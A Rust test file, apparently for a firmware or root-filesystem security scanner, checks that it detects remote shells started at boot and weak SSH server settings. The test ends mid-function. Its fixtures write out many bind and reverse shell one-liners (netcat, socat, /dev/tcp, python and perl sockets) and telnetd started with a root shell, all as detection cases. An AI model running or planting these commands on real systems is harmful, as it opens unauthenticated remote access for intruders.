use super::*;

const REMOTE: &str = "no-remote-shell-at-boot";

#[test]
fn the_first_program_has_to_start() {
    let little = good();
    let rule = "init-can-start";
    assert_eq!(with(&little, rule), ["pass"]);
    little.link("/sbin/init", "/lib/systemd/systemd");
    assert!(why(&little, rule).contains("`/lib/systemd`"));
    little.link("/sbin/init", "/sbin/init");
    assert!(why(&little, rule).contains("leads to itself"));
    little.link("/sbin/init", "/etc/start");
    little.file("/etc/start", 0o644, "#!/bin/sh\n");
    assert!(why(&little, rule).contains("may not be started"));
    little.file("/etc/start", 0o755, "#!/bin/ksh\n");
    assert!(why(&little, rule).contains("`/bin/ksh`"));
    little.file("/etc/start", 0o755, "#!/bin/sh\n");
    assert_eq!(with(&little, rule), ["pass"]);
    let needs = Make {
        needed: vec!["libgone.so.1".to_string()],
        ..linked()
    };
    little.file("/etc/start", 0o755, needs.bytes());
    assert!(why(&little, rule).contains("`libgone.so.1`"));
    little.file("/etc/start", 0o755, "text");
    assert!(why(&little, rule).contains("neither a program"));
    // The kernel is told to start another one.
    little.file(
        "/boot/cmdline.txt",
        0o644,
        "root=/dev/mmcblk0p2 init=/bin/first\n",
    );
    assert_eq!(with(&little, rule), ["/bin/first"]);
    assert!(why(&little, rule).contains("/boot/cmdline.txt"));
}

#[test]
fn telnet_is_found_in_every_way_to_start_it() {
    let inittab = |line: &str| {
        let little = good();
        little
            .link("/bin/telnetd", "busybox")
            .link("/bin/nc", "busybox")
            .link("/bin/inetd", "busybox")
            .file("/usr/bin/python3", 0o755, linked().bytes())
            .file("/usr/bin/perl", 0o755, linked().bytes())
            .file("/usr/bin/wetty", 0o755, linked().bytes())
            .file(
                "/etc/inittab",
                0o644,
                format!("::sysinit:/etc/init.d/rcS\n{line}\n"),
            );
        little
    };
    for (line, found) in [
        ("::respawn:/bin/telnetd -F -l /bin/sh", "telnetd"),
        ("::once:telnetd", "telnetd"),
        ("::once:busybox telnetd -l /bin/login", "telnetd"),
        (
            "tty1:2345:respawn:/bin/sh -c 'nc -l -p 23 -e /bin/sh'",
            "nc",
        ),
        ("::once:sh -i | nc -l -p 23", "nc"),
        ("::once:/bin/sh -i >/dev/tcp/10.0.0.1/99", "sh"),
        (
            "::once:python3 -c 'import socket,pty;s=socket.socket();pty.spawn(\"/bin/sh\")'",
            "python3",
        ),
        (
            "::once:/usr/bin/perl -e 'use Socket;socket(S,2,1,6);exec(\"/bin/sh -i\");'",
            "perl",
        ),
        ("::respawn:wetty --port 3000", "wetty"),
    ] {
        let little = inittab(line);
        assert_eq!(
            with(&little, REMOTE),
            [format!("/etc/inittab: {found}")],
            "{line}"
        );
    }
    for line in [
        "#::respawn:/bin/telnetd",
        "::shutdown:/bin/telnetd",
        "::once:echo telnetd",
        "::once:killall telnetd",
        "::once:/bin/gone/telnetd",
        "::once:nc -z host 80",
        "::respawn:/bin/httpd -f",
        "::once:python3 -c 'import socket;print(socket.gethostname())'",
        "::once:python3 -c 'import os;os.execv(\"/bin/sh\",[])'",
        "::respawn:wetty --ssl-key /etc/a --ssl-cert /etc/b",
    ] {
        assert_eq!(with(&inittab(line), REMOTE), ["pass"], "{line}");
    }
    // What was looked for is said, also where nothing was found.
    let note = of(&inittab("").look(None), REMOTE).note.clone();
    let note = note.unwrap_or_default();
    assert!(
        note.contains("programs by their names, such as `telnetd`"),
        "{note}"
    );
    // A program that is not there starts nothing.
    let little = inittab("::respawn:telnetd");
    little.remove("/bin/telnetd");
    assert_eq!(with(&little, REMOTE), ["pass"]);
    // Scripts, and what they read and start.
    let little = inittab("");
    little
        .file(
            "/etc/init.d/rcS",
            0o755,
            "#!/bin/sh\nfor i in /etc/init.d/S??*; do $i start; done\n",
        )
        .file(
            "/etc/init.d/S50net",
            0o755,
            "#!/bin/sh\n. /etc/default/net\ncase $1 in start) $DAEMON $ARGS;; esac\n",
        )
        .file(
            "/etc/default/net",
            0o644,
            "DAEMON=/bin/telnetd\nARGS='-l /bin/sh'\n",
        );
    assert_eq!(with(&little, REMOTE), ["/etc/init.d/S50net: telnetd"]);
    // One that waits for connections, and only when it is started.
    let little = inittab("");
    little.file(
        "/etc/inetd.conf",
        0o644,
        "#ftp stream tcp nowait root ftpd ftpd\n\
         telnet stream tcp nowait root /bin/telnetd telnetd\n",
    );
    assert_eq!(with(&little, REMOTE), ["pass"]);
    little.file("/etc/inittab", 0o644, "::respawn:inetd -f\n");
    assert_eq!(with(&little, REMOTE), ["/etc/inetd.conf: telnetd"]);
}

pub(super) fn with_systemd() -> Little {
    let little = good();
    let units = "/usr/lib/systemd/system";
    little
        .file("/usr/lib/systemd/systemd", 0o755, linked().bytes())
        .link("/sbin/init", "/usr/lib/systemd/systemd")
        .file(
            &format!("{units}/basic.target"),
            0o644,
            "[Unit]\nDescription=x\n",
        )
        .file(
            &format!("{units}/multi-user.target"),
            0o644,
            "[Unit]\nRequires=basic.target\n",
        )
        .link(&format!("{units}/default.target"), "multi-user.target")
        .link("/usr/sbin/telnetd", "/bin/busybox")
        .file(
            &format!("{units}/telnet.socket"),
            0o644,
            "[Socket]\nAccept=yes\n",
        )
        .file(
            &format!("{units}/telnet@.service"),
            0o644,
            "[Service]\nExecStart=-/usr/sbin/telnetd -i\n",
        );
    little
}

#[test]
fn units_count_only_when_they_are_started() {
    let little = with_systemd();
    // An inittab means nothing to systemd.
    little.file("/etc/inittab", 0o644, "::respawn:/usr/sbin/telnetd\n");
    assert_eq!(says(&little, None, REMOTE), ["pass"]);
    little.link(
        "/etc/systemd/system/multi-user.target.wants/telnet.socket",
        "/usr/lib/systemd/system/telnet.socket",
    );
    let found = ["/usr/lib/systemd/system/telnet@.service: telnetd"];
    assert_eq!(says(&little, None, REMOTE), found);
    // An old script counts unless there is a unit for it.
    let little = with_systemd();
    little
        .file("/etc/init.d/net", 0o755, "#!/bin/sh\n/usr/sbin/telnetd\n")
        .link("/etc/rc3.d/S20net", "../init.d/net");
    assert_eq!(says(&little, None, REMOTE), ["/etc/init.d/net: telnetd"]);
    little.file("/usr/lib/systemd/system/net.service", 0o644, "[Service]\n");
    assert_eq!(says(&little, None, REMOTE), ["pass"]);
}

#[test]
fn a_first_program_nobody_knows_is_no_pass() {
    let little = good();
    little
        .remove("/etc/inittab")
        .remove("/etc/init.d")
        .remove("/sbin/init")
        .file("/sbin/init", 0o755, linked().bytes());
    let rules = little.look(None);
    let rule = of(&rules, REMOTE);
    assert_eq!(rule.outcome, Outcome::Pass);
    assert!(rule.note.as_ref().unwrap().contains("no such server"));
    little.link("/bin/telnetd", "busybox");
    assert_eq!(says(&little, None, REMOTE), ["not_answered"]);
}

const TIGHT: &str = "PermitRootLogin no\nPasswordAuthentication no\nMACs hmac-sha2-256\n\
    MaxAuthTries 3\nLoginGraceTime 1m\nMaxStartups 10:30:60\nClientAliveInterval 300\n\
    DisableForwarding yes\nAllowUsers dev\n";

#[test]
fn an_ssh_server_is_held_against_every_row() {
    let rule = "ssh-server-settings";
    let little = with_ssh(TIGHT);
    assert_eq!(with(&little, rule), ["pass"]);
    let rules = little.look(Some(&declared()));
    // All but the one about tries: without passwords there is nothing to try.
    assert_eq!(of(&rules, rule).held.len(), 22);
    let little = with_ssh("PermitEmptyPasswords yes\nCiphers aes256-ctr,3des-cbc\n");
    let rules = little.look(Some(&declared()));
    let result = of(&rules, rule);
    let rows: Vec<&str> = result
        .findings
        .iter()
        .filter_map(|f| f.row.as_deref())
        .collect();
    assert_eq!(
        rows[..4],
        [
            "PermitEmptyPasswords",
            "PasswordAuthentication",
            "PermitRootLogin",
            "Ciphers"
        ]
    );
    let severities: Vec<_> = result.findings.iter().map(|f| f.severity).collect();
    assert_eq!(
        severities[1..3],
        [None, Some(crate::catalogue::Severity::Medium)]
    );
    assert!(result.findings[0].references[0].starts_with("ETSI EN 304 626 V1.0.1 (draft): "));
    // Only for some, and that is enough.
    let little = with_ssh(&format!(
        "{TIGHT}Match User dev\nPasswordAuthentication yes\n"
    ));
    assert_eq!(with(&little, rule), ["PasswordAuthentication"]);
}

#[test]
fn passwords_over_ssh_are_for_a_declaration_to_allow() {
    let rule = "ssh-server-settings";
    let little =
        with_ssh(&TIGHT.replace("PasswordAuthentication no", "PasswordAuthentication yes"));
    assert_eq!(with(&little, rule), ["PasswordAuthentication"]);
    assert_eq!(says(&little, None, rule), ["pass"]);
    let mut system = declared();
    let www = system.accounts.get_mut("www").unwrap();
    www.login = crate::system::Login::Password;
    assert_eq!(says(&little, Some(&system), rule), ["pass"]);
    // Asked for by way of PAM.
    let little = with_ssh(&format!("{TIGHT}UsePAM yes\n"));
    assert_eq!(with(&little, rule), ["KbdInteractiveAuthentication"]);
    // Root with a key, as declared.
    let by_key = TIGHT
        .replace("PermitRootLogin no", "PermitRootLogin prohibit-password")
        .replace("AllowUsers dev", "AllowUsers dev root");
    let little = with_ssh(&by_key);
    assert_eq!(with(&little, rule), ["PermitRootLogin"]);
    let mut system = declared();
    system.accounts.get_mut("root").unwrap().login = crate::system::Login::Key;
    assert_eq!(says(&little, Some(&system), rule), ["pass"]);
}

#[test]
fn dropbear_is_judged_by_how_it_is_started() {
    let rule = "ssh-server-settings";
    let little = good();
    little.link("/usr/sbin/dropbear", "/bin/busybox");
    assert_eq!(with(&little, rule), ["not_answered"]);
    little.file(
        "/etc/inittab",
        0o644,
        "::respawn:/usr/sbin/dropbear -F -s -w\n",
    );
    assert_eq!(with(&little, rule), ["pass"]);
    little.file(
        "/etc/inittab",
        0o644,
        "::respawn:/usr/sbin/dropbear -F -B\n",
    );
    assert_eq!(
        with(&little, rule),
        [
            "PermitEmptyPasswords",
            "PasswordAuthentication",
            "PermitRootLogin"
        ]
    );
}

#[test]
fn settings_without_a_server_do_not_count() {
    let little = good();
    little.file("/etc/ssh/sshd_config", 0o600, "PermitEmptyPasswords yes\n");
    assert_eq!(with(&little, "ssh-server-settings"), ["not_applicable"]);
}

/// It is known by its name, wherever it lies; where its settings are may only
/// be known to itself. Then there is no answer, and never "does not apply".
#[test]
fn an_ssh_server_that_lies_somewhere_else_is_one() {
    const RULE: &str = "ssh-server-settings";
    let little = good();
    little
        .file("/etc/init.d/sshd", 0o755, "#!/bin/sh\n")
        .file("/etc/pam.d/sshd", 0o644, "auth required pam_unix.so\n")
        .file(
            "/opt/ssh/etc/sshd_config",
            0o600,
            "PermitEmptyPasswords yes\n",
        );
    assert_eq!(with(&little, RULE), ["not_applicable"]);
    // Another one may be there all the same.
    little.file("/usr/sbin/tinysshd", 0o755, linked().bytes());
    let said = of(&little.look(None), RULE).clone().note.unwrap();
    assert!(said.contains("another name was not looked for"), "{said}");
    let own = "/opt/ssh/sbin/sshd";
    little.file(own, 0o755, linked().bytes());
    let answer = |little: &Little| of(&little.look(None), RULE).clone();
    let without = answer(&little);
    assert_eq!(without.outcome, Outcome::NotAnswered);
    assert!(without.note.unwrap().contains("`/opt/ssh/sbin/sshd`"));
    let says = [&linked().bytes()[..], b"\0/opt/ssh/etc/sshd_config\0"].concat();
    little.file(own, 0o755, says);
    assert!(with(&little, RULE).contains(&"PermitEmptyPasswords".to_string()));
    // The usual one is asked, and the other is named; one that starts too would
    // have to be asked as well.
    little.file("/usr/sbin/sshd", 0o755, linked().bytes()).file(
        "/etc/ssh/sshd_config",
        0o600,
        "PermitRootLogin no\n",
    );
    let both = answer(&little);
    let is = |row: &str| both.held.iter().any(|one| one == row);
    assert!(
        is("PermitEmptyPasswords") && is("PermitRootLogin"),
        "{both:?}"
    );
    assert!(both.note.unwrap().contains("`/opt/ssh/sbin/sshd`"));
    little.file("/etc/init.d/rcS", 0o755, format!("#!/bin/sh\n{own} -D\n"));
    assert!(answer(&little).held.is_empty());
    // One that nothing here starts.
    let little = good();
    little.file("/opt/bin/dropbear", 0o755, linked().bytes());
    assert_eq!(with(&little, RULE), ["not_answered"]);
}

/// Debian keeps the crontabs of accounts in a directory below the one others
/// keep them in: that one is no crontab itself.
#[test]
fn a_directory_among_the_crontabs_is_looked_into_and_is_none_itself() {
    let little = with_systemd();
    little
        .file("/usr/sbin/cron", 0o755, linked().bytes())
        .file(
            "/usr/lib/systemd/system/cron.service",
            0o644,
            "[Service]\nExecStart=/usr/sbin/cron -f\n",
        )
        .link(
            "/etc/systemd/system/multi-user.target.wants/cron.service",
            "/usr/lib/systemd/system/cron.service",
        )
        .dir("/var/spool/cron/crontabs", 0o1730)
        .dir("/etc/cron.daily/old", 0o755);
    assert_eq!(says(&little, None, REMOTE), ["pass"]);
    let table = "/var/spool/cron/crontabs/root";
    little.file(table, 0o600, "@reboot /usr/sbin/telnetd -l /bin/sh\n");
    assert_eq!(says(&little, None, REMOTE), [format!("{table}: telnetd")]);
}

/// A command that ends a program, or asks whether it is there, starts none: who
/// reads the crontabs is not running then.
#[test]
fn a_program_that_is_only_spoken_of_reads_nothing() {
    let of = |command: &str| {
        let little = good();
        little
            .tools()
            .file("/usr/sbin/telnetd", 0o755, linked().bytes())
            .file("/usr/sbin/crond", 0o755, linked().bytes())
            .file("/etc/init.d/rcS", 0o755, format!("#!/bin/sh\n{command}\n"))
            .file("/etc/crontab", 0o644, "@reboot root /usr/sbin/telnetd\n");
        says(&little, None, REMOTE)
    };
    for command in [
        "killall crond",
        "[ -x /usr/sbin/crond ] || true",
        "mkdir -p /run/crond",
        "echo 'no crond'",
        "start-stop-daemon --stop --exec /usr/sbin/crond",
    ] {
        assert_eq!(of(command), ["pass"], "{command}");
    }
    for command in ["crond", "start-stop-daemon --start --exec /usr/sbin/crond"] {
        assert_eq!(of(command), ["/etc/crontab: telnetd"], "{command}");
    }
}

/// `x.service` that starts this file.
fn starting(path: &str, says: &[u8]) -> Little {
    let little = with_systemd();
    little
        .file(path, 0o755, says)
        .file(
            "/usr/lib/systemd/system/x.service",
            0o644,
            format!("[Service]\nExecStart={path}\n"),
        )
        .link(
            "/etc/systemd/system/multi-user.target.wants/x.service",
            "/usr/lib/systemd/system/x.service",
        );
    little
}

/// Nobody can say by reading what a script for no shell does. That a name
/// stands in it can be said, and no more than that.
#[test]
fn a_name_in_a_script_for_no_shell_is_found_and_no_more_is_said() {
    let path = "/usr/local/sbin/start-it";
    for (language, code) in [
        ("python3", "os.execv(\"/usr/sbin/telnetd\", [\"x\"])"),
        (
            "python3",
            "subprocess.run(['nc', '-l', '-p', '23', '-e', 'sh'])",
        ),
        ("perl", "exec '/usr/sbin/telnetd -l /bin/sh';"),
        ("lua", "os.execute(\"telnetd -l /bin/sh\")"),
        ("awk", "BEGIN { system(\"telnetd\") }"),
        ("ucode", "system([ 'telnetd', '-l' ]);"),
    ] {
        let little = starting(path, format!("#!/usr/bin/{language}\n{code}\n").as_bytes());
        let server = if code.contains("nc") && !code.contains("telnetd") {
            "nc"
        } else {
            "telnetd"
        };
        assert_eq!(
            says(&little, None, REMOTE),
            [format!("{path}: {server}")],
            "{code}"
        );
        let rules = little.look(None);
        let why = &of(&rules, REMOTE).findings[0].why;
        assert!(why.starts_with("The name stands in this file"), "{why}");
        assert!(!why.contains("shell") && !why.contains("login"), "{why}");
    }
    for nothing in [
        "# instead of telnetd",
        "-- telnetd was here",
        "import telnetdlib, my_telnetd",
        "nc = count(x)",
        "print('nothing')",
    ] {
        let little = starting(path, format!("#!/usr/bin/python3\n{nothing}\n").as_bytes());
        assert_eq!(says(&little, None, REMOTE), ["pass"], "{nothing}");
    }
}

/// The same for a compiled program, whoever brought it.
#[test]
fn a_name_in_a_program_of_nobodys_is_found() {
    let path = "/usr/local/sbin/start-it";
    let program = |text: &str| [&linked().bytes()[..], b"\0", text.as_bytes(), b"\0"].concat();
    let little = starting(path, &program("/usr/sbin/telnetd"));
    assert_eq!(says(&little, None, REMOTE), [format!("{path}: telnetd")]);
    // One that is many in one has all of their names in it.
    let little = starting(path, &program("BusyBox v1.36.1\0telnetd\0ftpd"));
    assert_eq!(says(&little, None, REMOTE), ["pass"]);
    // Who registered it changes nothing.
    let little = starting(path, &program("/usr/sbin/telnetd"));
    register(&little, &[path]);
    assert_eq!(says(&little, None, REMOTE), [format!("{path}: telnetd")]);
    // Words that are no command: a rule for a sandbox, a name in a list.
    for nothing in [
        "# Allow using netcat as client.\n/{,usr/}bin/nc{,.openbsd} ixr,\n",
        "libtelnetd",
        "/etc/telnetd.conf",
        "xnc -l",
        "vsftpd.conf(5)",
    ] {
        let little = starting(path, &program(nothing));
        assert_eq!(says(&little, None, REMOTE), ["pass"], "{nothing}");
    }
    for command in [
        "exec nc -l -p 23 -e /bin/sh",
        "/bin/sh -c '/usr/bin/socat x'",
    ] {
        let little = starting(path, &program(command));
        assert_ne!(says(&little, None, REMOTE), ["pass"], "{command}");
    }
}

/// A package database that says a package brought these files.
fn register(little: &Little, files: &[&str]) {
    little
        .file(
            "/var/lib/dpkg/status",
            0o644,
            "Package: x\nStatus: install ok installed\nVersion: 1\n",
        )
        .file("/var/lib/dpkg/info/x.list", 0o644, files.join("\n") + "\n");
}

/// Files that only a known first program reads say nothing about what one of
/// somebody's own starts, whatever lies about.
#[test]
fn what_nobody_reads_is_no_evidence_for_a_first_program_of_ones_own() {
    let own = |name: &str, says: &[u8]| {
        let little = with_systemd();
        little.file(name, 0o755, says).link("/sbin/init", name);
        little
    };
    let program = linked().bytes();
    let little = own("/usr/sbin/own-init", &program);
    let without = of(&little.look(None), REMOTE).clone();
    assert_eq!(without.outcome, Outcome::NotAnswered, "{without:?}");
    assert!(without
        .note
        .as_ref()
        .unwrap()
        .contains("What `/sbin/init` starts is not known here"));
    let lie_about = |little: &Little, line: &str| {
        little
            .file("/etc/inittab", 0o644, format!("::sysinit:{line}\n"))
            .file("/etc/init.d/rcS", 0o755, format!("#!/bin/sh\n{line}\n"))
            .file("/etc/rc.local", 0o755, format!("#!/bin/sh\n{line}\n"))
            .file("/etc/service/x/run", 0o755, format!("#!/bin/sh\n{line}\n"))
            .file("/etc/dinit.d/x", 0o644, format!("command = {line}\n"))
            .file("/etc/cron.d/x", 0o644, format!("@reboot root {line}\n"));
    };
    for line in ["/bin/true", "/usr/sbin/telnetd -l /bin/sh"] {
        lie_about(&little, line);
        assert_eq!(of(&little.look(None), REMOTE), &without, "{line}");
    }
    // It is BusyBox by what is in it, but it was not made to be its `init`.
    let copy = [&program[..], b"\0BusyBox v1.36.1\0/etc/inittab\0"].concat();
    let little = own("/usr/sbin/own-init", &copy);
    lie_about(&little, "/bin/true");
    assert_eq!(says(&little, None, REMOTE), ["not_answered"]);
    // A script says itself what it starts, and hands over to one that is known.
    let line = "/usr/sbin/telnetd -l /bin/sh";
    let little = own("/etc/start", b"#!/bin/sh\nmount -t proc proc /proc\n");
    lie_about(&little, line);
    assert_eq!(says(&little, None, REMOTE), ["pass"]);
    let little = own(
        "/etc/start",
        b"#!/bin/sh\nmount -t proc proc /proc\nexec busybox init\n",
    );
    lie_about(&little, line);
    assert_eq!(
        says(&little, None, REMOTE),
        [
            "/etc/inittab: telnetd",
            "/etc/init.d/rcS: telnetd",
            "/etc/rc.local: telnetd"
        ]
    );
}

/// A file that is only called `init` is known by what it reads.
#[test]
fn a_first_program_called_init_is_known_by_what_is_in_it() {
    let line = "::respawn:/usr/sbin/telnetd -l /bin/sh\n";
    for (text, found) in [
        ("INIT: version\0/etc/inittab", "/etc/inittab: telnetd"),
        ("BusyBox v1.36.1", "/etc/inittab: telnetd"),
        ("/sbin/procd", "/etc/inittab: telnetd"),
        ("nothing of the kind", "not_answered"),
    ] {
        let little = with_systemd();
        little
            .remove("/sbin/init")
            .file(
                "/sbin/init",
                0o755,
                [&linked().bytes()[..], b"\0", text.as_bytes()].concat(),
            )
            .file("/etc/inittab", 0o644, line);
        assert_eq!(says(&little, None, REMOTE), [found], "{text}");
    }
}

fn note(little: &Little) -> String {
    let rules = little.look(None);
    of(&rules, REMOTE).note.clone().unwrap_or_default()
}

/// What an ordinary system has, and what is no finding and costs no answer.
///
/// A connector on a socket that is a file joins two programs of this system:
/// nobody comes in over the network.
#[test]
fn a_connector_on_a_file_is_no_remote_shell() {
    let of = |line: &str| {
        let little = with_systemd();
        let text = "\0/bin/netcat\0usage: nc -l\0";
        little
            .file(
                "/usr/bin/netcat",
                0o755,
                [&linked().bytes()[..], text.as_bytes()].concat(),
            )
            .link("/usr/bin/nc", "netcat")
            .link("/usr/bin/ncat", "netcat")
            .file("/usr/bin/socat", 0o755, linked().bytes())
            .remove("/bin/sh")
            .file("/bin/sh", 0o755, linked().bytes())
            .file(
                "/usr/lib/systemd/system/x.service",
                0o644,
                format!("[Service]\nExecStart={line}\n"),
            )
            .link(
                "/etc/systemd/system/multi-user.target.wants/x.service",
                "/usr/lib/systemd/system/x.service",
            );
        says(&little, None, REMOTE)
    };
    for line in [
        // The stages of cloud-init wait for each other like this.
        "sh -c 'echo \"start\" | nc -Uu -W1 /run/x/a.sock -s /run/x/a-return.sock | sh'",
        "nc -lkU /run/x.sock -e /bin/sh",
        "ncat --unixsock -l /run/x.sock -e /bin/sh",
        "socat UNIX-LISTEN:/run/x.sock,fork EXEC:/bin/sh",
        "socat EXEC:/bin/sh unix-connect:/run/x.sock",
        "socat -d -d -t 5 ABSTRACT-LISTEN:x EXEC:/bin/sh,pty",
    ] {
        assert_eq!(of(line), ["pass"], "{line}");
    }
    for (line, server) in [
        ("nc -lu -p 23 -e /bin/sh", "nc"),
        ("sh -c 'nc 10.0.0.1 23 | sh'", "nc"),
        ("nc -l -sU -p 23 -e /bin/sh", "nc"),
        ("socat TCP-LISTEN:23,fork EXEC:/bin/sh", "socat"),
        ("socat EXEC:/bin/sh openssl:10.0.0.1:23", "socat"),
        ("socat VSOCK-LISTEN:23 SYSTEM:sh", "socat"),
    ] {
        assert_eq!(
            of(line),
            [format!("/usr/lib/systemd/system/x.service: {server}")],
            "{line}"
        );
    }
}

/// Who gets the shell, and what of it, stands in the words of the command.
#[test]
fn who_gets_the_shell_is_told_by_the_command() {
    let of = |line: &str| {
        let little = with_systemd();
        for program in ["nc", "socat", "ttyd", "telnetd", "gotty"] {
            little.file(&format!("/usr/bin/{program}"), 0o755, linked().bytes());
        }
        little
            .file(
                "/usr/lib/systemd/system/x.service",
                0o644,
                format!("[Service]\nExecStart={line}\n"),
            )
            .link(
                "/etc/systemd/system/multi-user.target.wants/x.service",
                "/usr/lib/systemd/system/x.service",
            );
        let rules = little.look(None);
        let rule = super::of(&rules, REMOTE);
        rule.findings
            .first()
            .map(|one| one.why.clone())
            .unwrap_or_default()
    };
    for (line, says) in [
        (
            "nc -l -p 23 -e /bin/sh",
            "whoever reaches it needs no password",
        ),
        (
            "nc 10.0.0.1 23 -e /bin/sh",
            "with another machine by itself",
        ),
        (
            "socat TCP:10.0.0.1:23 EXEC:/bin/sh",
            "with another machine by itself",
        ),
        (
            "socat TCP-LISTEN:23,fork \"EXEC:/bin/sh /opt/x.sh\"",
            "over the network to `/opt/x.sh`",
        ),
        (
            "bash -c 'bash -i >& /dev/tcp/10.0.0.1/23 0>&1'",
            "neither is on the disk",
        ),
        // A whole command in one word, and what becomes a shell for root.
        ("nc -l -p 23 -c '/bin/sh -l'", "needs no password"),
        (
            "nc -L -p 23 /bin/sh",
            "whoever reaches it needs no password",
        ),
        (
            "socat TCP-LISTEN:23,fork EXEC:'su - www',pty",
            "needs no password",
        ),
        ("nc -lk -p 23 -e '/bin/login -f www'", "needs no password"),
        ("nc -lk -p 23 -e /bin/login", "without encryption"),
        (
            "socat TCP6-LISTEN:23,fork SYSTEM:login",
            "without encryption",
        ),
    ] {
        assert!(of(line).contains(says), "{line}: {}", of(line));
    }
    for line in [
        // What a script says goes out, and nothing comes in.
        "sh -c 'sh /opt/x.sh | nc 10.0.0.1 2003'",
        "nc -l -s 127.0.0.1 -p 23 -e /bin/sh",
        "socat TCP-LISTEN:23,bind=127.0.0.1,fork EXEC:/bin/sh",
        "socat TCP:localhost:23 EXEC:/bin/sh",
        "ttyd -i lo /bin/sh",
        "ttyd -i /run/ttyd.sock /bin/sh",
        "gotty -a 127.0.0.1 /bin/sh",
        "telnetd -F -b 127.0.0.1",
        "nc -l -p 23 -c '/opt/own/handler -i'",
        "socat TCP-LISTEN:23,fork EXEC:/opt/own/login-page",
        "socat TCP-LISTEN:23,fork EXEC:'su www -c /opt/own/handler'",
    ] {
        assert_eq!(of(line), "", "{line}");
    }
    let asks =
        "/bin/true\n[Unit]\nConditionPathExists=/etc/x\n[Service]\nExecStart=/usr/bin/telnetd";
    assert!(
        of(asks).contains("only if the conditions in its unit are met"),
        "{}",
        of(asks)
    );
}

/// What gets everything that comes over the network, and is no shell, is named:
/// nobody looked at what it does.
#[test]
fn a_program_that_is_handed_the_network_is_told() {
    let little = good();
    little.file("/usr/bin/socat", 0o755, linked().bytes()).file(
        "/etc/init.d/rcS",
        0o755,
        "#!/bin/sh\nsocat TCP-LISTEN:80,fork EXEC:'/opt/own/page -v' &\n",
    );
    let rules = little.look(None);
    let rule = super::of(&rules, REMOTE);
    let note = rule.note.as_deref().unwrap_or_default();
    assert!(rule.findings.is_empty(), "{rule:?}");
    assert!(
        note.contains("1 command hands what comes over the network"),
        "{note}"
    );
    assert!(
        note.contains("/opt/own/page for socat in /etc/init.d/rcS"),
        "{note}"
    );
}

/// What is started in each branch is started each time, whatever it is told.
#[test]
fn what_each_branch_starts_hangs_on_none_of_them() {
    let of = |script: &str| {
        let little = good();
        little
            .file("/usr/sbin/telnetd", 0o755, linked().bytes())
            .file("/etc/init.d/rcS", 0o755, format!("#!/bin/sh\n{script}\n"));
        why(&little, REMOTE)
    };
    for script in [
        "[ -e /run/a ] && telnetd -K || telnetd",
        "if grep -q x /run/a; then telnetd -p 24; else telnetd; fi",
        "case \"$(uname -n)\" in a*) telnetd ;; b*) telnetd -p 24 ;; *) telnetd -p 25 ;; esac",
        "if [ -z \"$(cat /run/a)\" ]; then telnetd; else telnetd -p \"$(cat /run/a)\"; fi",
    ] {
        let why = of(script);
        assert!(!why.contains("only"), "{script}: {why}");
    }
    for (script, only) in [
        (
            "[ -e /run/a ] && telnetd",
            "only where `[ -e /run/a ]` succeeds.",
        ),
        (
            "case \"$(uname -n)\" in a*) telnetd ;; b*) telnetd ;; esac",
            "only where `$(uname -n)` is `a*`, or only where `$(uname -n)` is `b*`.",
        ),
        // What stands around both, and a branch before them that starts nothing.
        (
            "if [ -e /run/a ]; then if [ -e /run/b ]; then telnetd; else telnetd -K; fi; fi",
            "only where `[ -e /run/a ]` succeeds.",
        ),
        (
            "case \"$(uname -n)\" in a*) ;; b*) telnetd ;; *) telnetd -p 25 ;; esac",
            "only where `$(uname -n)` is not `a*`.",
        ),
        (
            "if [ -e /run/a ]; then :; elif [ -e /run/b ]; then telnetd; else telnetd -K; fi",
            "only where `[ -e /run/a ]` fails.",
        ),
        // Nobody calls it.
        (
            "own() { if [ -e /run/b ]; then telnetd; else telnetd -K; fi; }",
            "only by a function `own` of `/etc/init.d/rcS` that nothing is seen to call.",
        ),
    ] {
        let why = of(script);
        assert!(why.ends_with(only), "{script}: {why}");
    }
}

/// What a link is and where it leads stands on the disk, and some devices the
/// kernel makes itself.
#[test]
fn a_script_that_asks_about_links_and_devices_has_an_answer() {
    let of = |script: &str| {
        let little = good();
        little
            .tools()
            .file("/usr/sbin/telnetd", 0o755, linked().bytes())
            .file("/etc/real", 0o644, "x")
            .link("/etc/own", "real")
            .link("/var/run", "/run")
            .file("/etc/init.d/rcS", 0o755, format!("#!/bin/sh\n{script}\n"));
        match &says(&little, None, REMOTE)[..] {
            [one] if one == "pass" => "never".to_string(),
            _ => why(&little, REMOTE),
        }
    };
    for script in [
        "[ -L /etc/own ] && telnetd",
        "[ -h /etc/own ] && [ ! -L /etc/real ] && telnetd",
        "[ \"$(readlink /etc/own)\" = real ] && telnetd",
        "cd /etc; [ \"$(readlink own)\" = real ] && telnetd",
        "[ \"$(readlink -f /etc/own)\" = /etc/real ] && telnetd",
        "if [ ! -c /dev/null ]; then exit 1; fi; telnetd",
        "[ -L /var/run ] && telnetd",
    ] {
        let why = of(script);
        assert!(why != "never" && !why.contains("only"), "{script}: {why}");
    }
    for script in [
        "[ -L /etc/real ] && telnetd",
        "[ -L /etc/none ] && telnetd",
        "[ ! -L /var/run ] && [ -d /var/run ] && telnetd",
        "[ -b /dev/null ] && telnetd",
        "[ -n \"$(readlink /etc/real)\" ] && telnetd",
    ] {
        assert_eq!(of(script), "never", "{script}");
    }
    // What is in memory by then may be anything.
    for script in ["[ -L /run/x ] && telnetd", "[ -L /dev/sound ] && telnetd"] {
        assert!(of(script).contains("only where"), "{script}");
    }
}

/// inetd is told which of the many a program is to be, whatever the program is
/// called.
#[test]
fn a_program_that_is_many_in_one_has_several_names() {
    let of = |server: &str| {
        let little = good();
        little
            .file("/usr/sbin/inetd", 0o755, linked().bytes())
            .file("/bin/toybox-x86_64", 0o755, linked().bytes())
            .file("/bin/busybox.suid", 0o755, linked().bytes())
            .file("/bin/other", 0o755, linked().bytes())
            .file("/etc/init.d/rcS", 0o755, "#!/bin/sh\n/usr/sbin/inetd\n")
            .file(
                "/etc/inetd.conf",
                0o644,
                format!("telnet stream tcp nowait root {server} telnetd -i\n"),
            );
        says(&little, None, REMOTE)
    };
    for server in ["/bin/busybox", "/bin/busybox.suid", "/bin/toybox-x86_64"] {
        assert_eq!(of(server), ["/etc/inetd.conf: telnetd"], "{server}");
    }
    // Another one is only told that it is called so.
    assert_eq!(of("/bin/other"), ["pass"]);
}

/// Without a first program the kernel does what it can.
#[test]
fn what_starts_without_a_first_program_is_said() {
    let rule = "init-can-start";
    let little = good();
    little.remove("/sbin/init");
    let says = why(&little, rule);
    assert!(
        says.contains("nothing on the disk tells the kernel"),
        "{says}"
    );
    assert!(says.contains("starts `/bin/sh` then"), "{says}");
